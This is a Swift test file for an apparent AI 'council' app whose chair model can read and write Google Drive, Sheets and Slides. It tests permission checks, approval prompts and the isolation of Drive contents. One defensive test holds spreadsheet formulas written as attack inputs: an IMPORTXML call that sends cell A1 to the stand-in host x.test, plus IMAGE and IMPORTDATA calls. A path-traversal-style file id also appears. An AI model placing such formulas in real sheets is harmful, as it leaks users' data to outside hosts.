import XCTest
#if canImport(FoundationNetworking)
import FoundationNetworking
#endif
@testable import CouncilCore

final class DriveTests: XCTestCase {
    /// Answers by URL and records every request.
    final class FakeDrive: HTTPTransport, @unchecked Sendable {
        private let lock = NSLock()
        private(set) var requests: [URLRequest] = []
        var replaced = 1
        var slidesFail = false
        func lines(for request: URLRequest) async throws -> AsyncThrowingStream<String, Error> { fatalError() }
        func data(for request: URLRequest) async throws -> Data {
            lock.withLock { requests.append(request) }
            let url = request.url!.absoluteString
            if url.contains("slides.googleapis.com") {
                if url.contains(":batchUpdate"), slidesFail { throw ProviderError.http(status: 500, message: "Busy.") }
                return Data(#"{"presentationId":"deck1","slides":[{"objectId":"p"}]}"#.utf8)
            }
            if url.contains("values:batchGet") { return Data(#"{"valueRanges":[{"values":[["Item","Cost"],["Van","900"]]},{}]}"#.utf8) }
            if url.contains("sheets.googleapis.com") {
                return Data((url.contains("/values/") ? #"{"values":[["OLD",5]]}"# : #"{"sheets":[{"properties":{"title":"Costs"}},{"properties":{"title":"Jeff's"}}]}"#).utf8)
            }
            if url.contains("fields=parents") { return Data(#"{"parents":["root1"]}"#.utf8) }
            if url.contains("/files/sheet1") { return Data(#"{"id":"sheet1","name":"Budget","mimeType":"application/vnd.google-apps.spreadsheet"}"#.utf8) }
            if url.contains("/files/dir1") { return Data(#"{"id":"dir1","name":"Vans","mimeType":"application/vnd.google-apps.folder"}"#.utf8) }
            if url.contains("/files/deck1") { return Data("{}".utf8) }
            if url.contains("/files?"), !url.contains("/upload/"), request.httpMethod == "POST" { return Data(#"{"id":"dir2","name":"New","mimeType":"application/vnd.google-apps.folder"}"#.utf8) }
            if url.contains("/upload/") { return Data(#"{"id":"new1","name":"Notes.pdf","mimeType":"application/pdf"}"#.utf8) }
            if url.contains(":batchUpdate") { return Data(#"{"replies":[{"replaceAllText":{"occurrencesChanged":\#(replaced)}}]}"#.utf8) }
            if url.contains("/export") { return Data("SECRET BUDGET 900".utf8) }
            if url.contains("/files/doc1") { return Data(#"{"id":"doc1","name":"Real Name","mimeType":"application/vnd.google-apps.document"}"#.utf8) }
            if url.contains("/files?") { return Data(#"{"files":[{"id":"doc1","name":"Real Name","mimeType":"application/vnd.google-apps.document"}]}"#.utf8) }
            throw ProviderError.http(status: 404, message: "File not found.")
        }
        var writes: [URLRequest] { requests.filter { $0.httpMethod != "GET" } }
    }

    final class Asked: @unchecked Sendable { var approvals: [DriveApproval] = [] }

    private func tools(_ drive: FakeDrive, _ permissions: DrivePermissions, says yes: Bool = true, asked: Asked = Asked()) -> DriveTools {
        DriveTools(permissions: permissions, transport: drive, accessToken: { "TOKEN" }, renderPDF: { _, _ in Data("%PDF".utf8) },
                   approve: { asked.approvals.append($0); return yes })
    }

    private let all = DrivePermissions(read: true, create: true, edit: true)

    func testPermissionsBlockEachActionWithoutCallingGoogle() async {
        let actions = [
            DriveAction(action: .search, query: "x"), DriveAction(action: .read, fileID: "doc1"),
            DriveAction(action: .createDocument, title: "t", text: "x"), DriveAction(action: .createPDF, title: "t", text: "x"),
            DriveAction(action: .append, fileID: "doc1", text: "x"), DriveAction(action: .replace, fileID: "doc1", text: "x", find: "y"),
        ]
        let drive = FakeDrive()
        for action in actions {
            let result = await tools(drive, DrivePermissions()).perform(action)
            XCTAssertTrue(result.report.hasPrefix("Not done."))
            XCTAssertNil(result.change)
        }
        XCTAssertTrue(drive.requests.isEmpty)
    }

    func testEveryWriteAsksFirstAndNoMeansNoWrite() async {
        let drive = FakeDrive(), asked = Asked()
        let tools = tools(drive, all, says: false, asked: asked)
        for action in [DriveAction(action: .createPDF, title: "Notes", text: "hi"), DriveAction(action: .append, fileID: "doc1", text: "hi"),
                       DriveAction(action: .replace, fileID: "doc1", text: "b", find: "a")] {
            let result = await tools.perform(action)
            XCTAssertNil(result.change)
        }
        XCTAssertEqual(asked.approvals.count, 3)
        XCTAssertTrue(asked.approvals[1].summary.contains("Real Name")) // The real name, not the chair's word for it.
        XCTAssertTrue(drive.writes.isEmpty)
    }

    func testWritesReachGoogle() async throws {
        let drive = FakeDrive()
        let pdf = await tools(drive, all).perform(DriveAction(action: .createPDF, title: "Notes", text: "hi"))
        XCTAssertEqual(pdf.change, "Created \"Notes.pdf\" in Google Drive")
        let upload = String(decoding: drive.writes[0].httpBody!, as: UTF8.self)
        XCTAssertTrue(upload.contains("%PDF") && upload.contains(#""name":"Notes.pdf""#))
        XCTAssertEqual(drive.writes[0].value(forHTTPHeaderField: "Authorization"), "Bearer TOKEN")

        let add = await tools(drive, all).perform(DriveAction(action: .append, fileID: "doc1", text: "more"))
        XCTAssertEqual(add.change, "Updated \"Real Name\" in Google Drive")
        XCTAssertEqual(drive.writes[1].url?.absoluteString, "https://docs.googleapis.com/v1/documents/doc1:batchUpdate")
    }

    func testReplaceThatMatchesNothingIsNotReportedAsAChange() async {
        let drive = FakeDrive()
        drive.replaced = 0
        let result = await tools(drive, all).perform(DriveAction(action: .replace, fileID: "doc1", text: "b", find: "a"))
        XCTAssertNil(result.change)
        XCTAssertTrue(result.report.contains("nothing changed"))
    }

    func testOddInputIsHandledSafely() async {
        let drive = FakeDrive()
        _ = await tools(drive, all).perform(DriveAction(action: .search, query: "Jeff's a+b"))
        XCTAssertTrue(drive.requests[0].url!.absoluteString.contains("%5C'") && drive.requests[0].url!.absoluteString.contains("%2B"))
        let bad = await tools(drive, all).perform(DriveAction(action: .read, fileID: "../about?x"))
        XCTAssertTrue(bad.report.contains("valid file_id"))
        XCTAssertEqual(drive.requests.count, 1)
        XCTAssertEqual(DriveAction.parse("```json\n{\"action\":\"read\",\"file_id\":\"a\"}\n```")?.fileID, "a")
        XCTAssertNil(DriveAction.parse(#"{"action":"delete","file_id":"a"}"#))
    }

    private var newActions: [DriveAction] {
        [DriveAction(action: .createSpreadsheet, title: "t", rows: [["a"]]), DriveAction(action: .createFolder, title: "t"),
         DriveAction(action: .createPresentation, title: "t", slides: [.init(title: "a", text: "b")]),
         DriveAction(action: .appendRows, fileID: "sheet1", rows: [["a"]]), DriveAction(action: .move, fileID: "doc1", folderID: "dir1"),
         DriveAction(action: .setCells, fileID: "sheet1", rows: [["a"]], range: "A1")]
    }

    func testSheetsSlidesAndFoldersNeedPermissionAndAYes() async {
        let drive = FakeDrive(), asked = Asked()
        for action in newActions {
            let blocked = await tools(drive, DrivePermissions(read: true)).perform(action)
            XCTAssertTrue(blocked.report.contains("not allowed"))
        }
        XCTAssertTrue(drive.requests.isEmpty)
        for action in newActions {
            let refused = await tools(drive, all, says: false, asked: asked).perform(action)
            XCTAssertTrue(refused.report.contains("said no"))
            XCTAssertNil(refused.change)
        }
        XCTAssertEqual(asked.approvals.count, newActions.count)
        XCTAssertTrue(asked.approvals.last!.detail.contains("OLD | 5")) // Shows what would be overwritten.
        XCTAssertTrue(drive.writes.isEmpty)
    }

    func testSheets() async throws {
        let drive = FakeDrive()
        let action = try XCTUnwrap(DriveAction.parse(#"{"action":"create_spreadsheet","title":"B","folder_id":"dir1","rows":[["Say \"hi\"",900,1.5,true,null]]}"#))
        let made = await tools(drive, all).perform(action)
        XCTAssertTrue(made.change!.contains("the folder \"Vans\""))
        let upload = String(decoding: drive.writes[0].httpBody!, as: UTF8.self)
        XCTAssertTrue(upload.contains(#""Say ""hi""","900","1.5","TRUE","""#) && upload.contains(#""parents":["dir1"]"#))

        _ = await tools(drive, all).perform(DriveAction(action: .setCells, fileID: "sheet1", rows: [["x"]], range: "My Tab!A1:B2"))
        XCTAssertEqual(drive.writes[1].httpMethod, "PUT")
        XCTAssertTrue(drive.writes[1].url!.absoluteString.contains("/values/My%20Tab%21A1%3AB2?valueInputOption=USER_ENTERED"))
        _ = await tools(drive, all).perform(DriveAction(action: .appendRows, fileID: "sheet1", rows: [["x"]]))
        XCTAssertTrue(drive.writes[2].url!.absoluteString.contains("/values/A1:append?"))

        let read = await tools(drive, all).perform(DriveAction(action: .read, fileID: "sheet1"))
        XCTAssertTrue(read.report.contains("[Tab: Costs]\nItem | Cost\nVan | 900") && read.report.contains("[Tab: Jeff's]"))
        let notSheet = await tools(drive, all).perform(DriveAction(action: .appendRows, fileID: "doc1", rows: [["x"]]))
        XCTAssertTrue(notSheet.report.contains("not a Google Sheet"))
    }

    func testFormulasThatCallOutAreRefused() async {
        let drive = FakeDrive()
        for bad: DriveAction.Cell in ["=IMPORTXML(\"https://x.test/?\"&A1,\"//a\")", " =if(1,image(\"https://x.test\"))", "+importdata(\"x\")"] {
            let result = await tools(drive, all).perform(DriveAction(action: .createSpreadsheet, title: "t", rows: [[bad]]))
            XCTAssertTrue(result.report.contains("not allowed"))
        }
        XCTAssertTrue(drive.requests.isEmpty)
        let fine = await tools(drive, all).perform(DriveAction(action: .createSpreadsheet, title: "t", rows: [["=SUM(A1:A2)", "Image (front)"]]))
        XCTAssertNotNil(fine.change)
    }

    func testSlidesAndFolders() async throws {
        let drive = FakeDrive()
        let action = DriveAction(action: .createPresentation, title: "Pitch", folderID: "dir1", slides: [.init(title: "Why", text: "a\nb"), .init(title: "End")])
        let deck = await tools(drive, all).perform(action)
        XCTAssertEqual(deck.change, "Created \"Pitch\" in the folder \"Vans\"")
        let body = try XCTUnwrap(JSONSerialization.jsonObject(with: drive.writes[1].httpBody!) as? [String: [[String: Any]]])
        XCTAssertEqual(body["requests"]!.map { $0.keys.first! },
                       ["createSlide", "insertText", "insertText", "createParagraphBullets", "createSlide", "insertText", "deleteObject"])
        XCTAssertEqual(drive.writes[2].httpMethod, "PATCH")
        XCTAssertTrue(drive.writes[2].url!.absoluteString.contains("addParents=dir1") && drive.writes[2].url!.absoluteString.contains("removeParents=root1"))

        drive.slidesFail = true
        let partial = await tools(drive, all).perform(action)
        XCTAssertTrue(partial.change!.contains("not finished"))
        let folder = await tools(drive, all).perform(DriveAction(action: .createFolder, title: "New"))
        XCTAssertEqual(folder.change, "Created \"New\" in Google Drive")
        let notFolder = await tools(drive, all).perform(DriveAction(action: .move, fileID: "sheet1", folderID: "doc1"))
        XCTAssertTrue(notFolder.report.contains("not a folder"))
    }

    func testScopes() {
        XCTAssertEqual(DrivePermissions(read: true).scopes, [DrivePermissions.readScope])
        XCTAssertEqual(DrivePermissions(read: true, create: true).scopes, [DrivePermissions.readScope, DrivePermissions.createScope])
        XCTAssertEqual(all.scopes, [DrivePermissions.fullScope])
        XCTAssertEqual(all.limited(to: [DrivePermissions.readScope]), DrivePermissions(read: true))
        XCTAssertFalse(all.isCovered(by: [DrivePermissions.readScope]))
    }

    // MARK: With the council

    private func session(share: Bool) async -> (gemini: ScriptedMember, claude: ScriptedMember, chat: Conversation) {
        let claude = ScriptedMember(.claude, intakes: [
            .text("DRIVE\n{\"action\":\"read\",\"file_id\":\"doc1\"}"), .text("COUNCIL\nI read it.\n---\nTheir budget is SECRET 900."),
        ])
        let gemini = ScriptedMember(.gemini)
        var permissions = all
        permissions.shareWithCouncil = share
        var engine = CouncilEngine(members: [claude, gemini])
        engine.chairTools = tools(FakeDrive(), permissions)
        var chat = Conversation()
        chat.ask("Can I afford it?")
        for await event in engine.convene(question: "Can I afford it?", history: []) { chat.apply(event) }
        return (gemini, claude, chat)
    }

    func testDriveContentsStayWithTheChairUnlessShared() async {
        let hidden = await session(share: false)
        XCTAssertTrue(hidden.claude.prompts[1].turns.last!.text.contains("SECRET BUDGET"))
        XCTAssertFalse(hidden.gemini.prompts.contains { $0.turns.contains { $0.text.contains("SECRET") } })
        let shared = await session(share: true)
        XCTAssertTrue(shared.gemini.prompts[0].turns.last!.text.contains("SECRET 900"))
    }

    func testLaterQuestionsDoNotLeakAnEarlierDriveReply() async {
        var chat = Conversation()
        chat.ask("What is my budget?")
        chat.apply(.chairStarted(.claude))
        chat.apply(.chairSaid(.claude, "It is SECRET 900.", usedDrive: true))
        XCTAssertEqual(chat.history().count, 1)
        XCTAssertEqual(chat.history(includingDrive: false), [])

        let claude = ScriptedMember(.claude, intake: .text("COUNCIL\nOK\n---\nBudget is SECRET 900.")), gemini = ScriptedMember(.gemini)
        let stream = CouncilEngine(members: [claude, gemini])
            .convene(question: "Buy it?", history: chat.history(), councilHistory: chat.history(includingDrive: false))
        for await _ in stream {}
        XCTAssertFalse(gemini.prompts.isEmpty)
        XCTAssertFalse(gemini.prompts.contains { $0.turns.contains { $0.text.contains("SECRET") } })
    }

    func testChangeIsLoggedAndAStuckChairSaysSo() async {
        let claude = ScriptedMember(.claude, intakes: [
            .text("DRIVE\n{\"action\":\"create_pdf\",\"title\":\"Notes\",\"text\":\"hi\"}"), .fail(.dropped),
        ])
        var engine = CouncilEngine(members: [claude, ScriptedMember(.gemini)])
        engine.chairTools = tools(FakeDrive(), all)
        var chat = Conversation()
        chat.ask("Save this")
        for await event in engine.convene(question: "Save this", history: []) { chat.apply(event) }
        XCTAssertEqual(chat.messages.map(\.kind), [.user, .notice, .chair(.claude)])
        XCTAssertTrue(chat.messages[2].text.contains("stuck"))
    }
}
